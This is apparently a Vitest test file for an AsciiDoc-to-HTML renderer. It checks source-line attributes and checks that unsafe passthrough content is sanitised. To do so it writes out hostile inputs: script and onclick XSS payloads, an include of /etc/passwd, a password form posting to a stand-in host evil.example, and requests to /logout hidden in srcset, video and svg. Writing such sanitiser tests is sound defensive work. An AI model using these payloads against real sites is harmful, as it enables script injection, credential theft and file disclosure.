// @vitest-environment jsdom
import {describe, expect, test} from 'vitest';
import {renderAsciidoc} from '../src/asciidoc';

const doc = `= Title

== Section A

Para one
line two.

* item 1
* item 2
+
continued

[source,c]
----
int x;
----
`;

describe('renderAsciidoc', () => {
  test('adds source lines to blocks, the end at the next block', async () => {
    const html = await renderAsciidoc(doc);
    expect(html).toContain('<h1>Title</h1>');
    expect(html).toContain('class="sect1" data-line-start="3" data-line-end="17"');
    expect(html).toContain('class="paragraph" data-line-start="5" data-line-end="8"');
    expect(html).toContain('class="ulist" data-line-start="8" data-line-end="13"');
    expect(html).toContain('data-line-start="9" data-line-end="13"');
    expect(html).toContain('class="listingblock" data-line-start="13" data-line-end="17"');
  });

  test('adds source lines to table rows, the end at the next row', async () => {
    const html = await renderAsciidoc('[cols=2]\n|===\n| A | B\n\n| 1 | 2\n| 3\n| 4\n|===\n\nafter\n');
    expect(html).toContain('data-line-start="1" data-line-end="10"');
    const rows = [...html.matchAll(/<tr data-line-start="(\d+)" data-line-end="(\d+)"/g)];
    expect(rows.map(m => [Number(m[1]), Number(m[2])])).toEqual([[3, 5], [5, 6], [6, 10]]);
  });

  test('keeps one range for a CSV table', async () => {
    const html = await renderAsciidoc(',===\nA,B\n\n1,2\n3,4\n,===\n');
    expect(html).toContain('data-line-start="1" data-line-end="7"');
    expect(html).not.toContain('<tr data-line-start');
  });

  test('ignores line attributes in passthrough HTML', async () => {
    const html = await renderAsciidoc(
      'Text pass:[<span data-line-start="1" data-line-end="1" class="rd-line-1-1">x</span>]\n'
    );
    expect(html).toContain('<span>x</span>');
    expect(html.match(/data-line-start/g)).toHaveLength(1);
  });

  test('gives a section the line where its first block starts', async () => {
    const html = await renderAsciidoc('== A\n\n++++\n<p>raw</p>\n++++\n\n== B\n');
    expect(html).toContain('class="sect1" data-line-start="1" data-line-end="7" data-title-end="3"');
    expect(html).toContain('class="sect1" data-line-start="7" data-line-end="8" data-title-end="8"');
  });

  test('counts the title and attribute lines above a block', async () => {
    const html = await renderAsciidoc('First para.\n\n.My listing title\n[source,c]\n----\nint x;\n----\n');
    expect(html).toContain('class="paragraph" data-line-start="1" data-line-end="3"');
    expect(html).toContain('class="listingblock" data-line-start="3" data-line-end="8"');
    const crlf = await renderAsciidoc('First para.\r\n\r\n.My listing title \r\n[source,c]\r\n----\r\nint x;\r\n----\r\n');
    expect(crlf).toContain('class="listingblock" data-line-start="3" data-line-end="8"');
  });

  test('shows each branch of a conditional block, with its source lines', async () => {
    const html = await renderAsciidoc(
      'Para one\n\n' +
        'ifdef::undefined-attr[]\nUnder ifdef\nendif::undefined-attr[]\n\n' +
        'ifndef::showtitle[]\nUnder ifndef\nendif::[]\n\n' +
        'ifeval::[1 == 2]\n----\nUnder ifeval\n----\nendif::[]\n\n' +
        'ifdef::undefined-attr[On one line]\n\n' +
        '\\ifdef::escaped[]\n'
    );
    const ranges = [...html.matchAll(/data-line-start="(\d+)" data-line-end="(\d+)">\s*<(?:p|pre|div class="content")>([^<]*)/g)]
      .map(m => [Number(m[1]), Number(m[2]), m[3].trim()]);
    expect(ranges).toEqual([
      [1, 4, 'Para one'],
      [4, 8, 'Under ifdef'],
      [8, 12, 'Under ifndef'],
      [12, 17, ''],
      [17, 19, 'On one line'],
      [19, 20, 'ifdef::escaped[]'],
    ]);
    expect(html).toContain('<pre>Under ifeval</pre>');
  });

  test('removes the marks of the rich diff from passthrough HTML', async () => {
    const html = await renderAsciidoc(
      'pass:[<div class="diff-cell keep unified-block" data-side="left" data-line="1" ' +
        'data-title-end="2"><ins class="diff-highlight-add">x</ins><div class="rd-diagram"></div></div>]\n'
    );
    expect(html).toContain('<div class="keep"><ins>x</ins><div></div></div>');
  });

  test('keeps the other classes of a block', async () => {
    const html = await renderAsciidoc('NOTE: text\n');
    expect(html).toContain('class="admonitionblock note" data-line-start="1"');
  });

  test('removes scripts from passthrough blocks', async () => {
    const html = await renderAsciidoc(
      '++++\n<script>alert(1)</script><b onclick="alert(2)">x</b>\n++++\n'
    );
    expect(html).not.toContain('<script');
    expect(html).not.toContain('onclick');
    expect(html).toContain('<b>x</b>');
  });

  test('does not include other files', async () => {
    const html = await renderAsciidoc('include::/etc/passwd[]\n');
    expect(html).not.toContain('root:');
  });

  test('shows alt text for relative images', async () => {
    const html = await renderAsciidoc('image::img/a.png[diagram]\n');
    expect(html).not.toContain('<img');
    expect(html).toContain('<span class="image-alt">[diagram]</span>');
  });

  test('links web images instead of loading them', async () => {
    const html = await renderAsciidoc('image::https://example.com/a.png[logo]\n');
    expect(html).not.toContain('<img');
    expect(html).toContain('<a href="https://example.com/a.png" class="image-alt">[logo]</a>');
  });

  test('loads data images', async () => {
    const html = await renderAsciidoc('image::data:image/png;base64,iVBO[dot]\n');
    expect(html).toContain('<img src="data:image/png;base64,iVBO" alt="dot"');
  });

  test('removes forms, styles and other loads from passthrough blocks', async () => {
    const html = await renderAsciidoc(
      '++++\n<p>a</p><style>:host{position:fixed}</style>' +
        '<form action="https://evil.example/c"><input type="password"><button>Go</button></form>' +
        '<div style="position:fixed">x</div><img src="data:image/png;base64,iVBO" srcset="/logout 1x">' +
        '<video poster="/logout" src="/logout"></video><svg><image href="/logout"/></svg>\n++++\n' +
        'video::/logout[]\n'
    );
    for (const text of ['<style', '<form', '<input', '<button', 'style=', 'srcset', '<video', 'poster', '<svg', '/logout']) {
      expect(html).not.toContain(text);
    }
  });
});
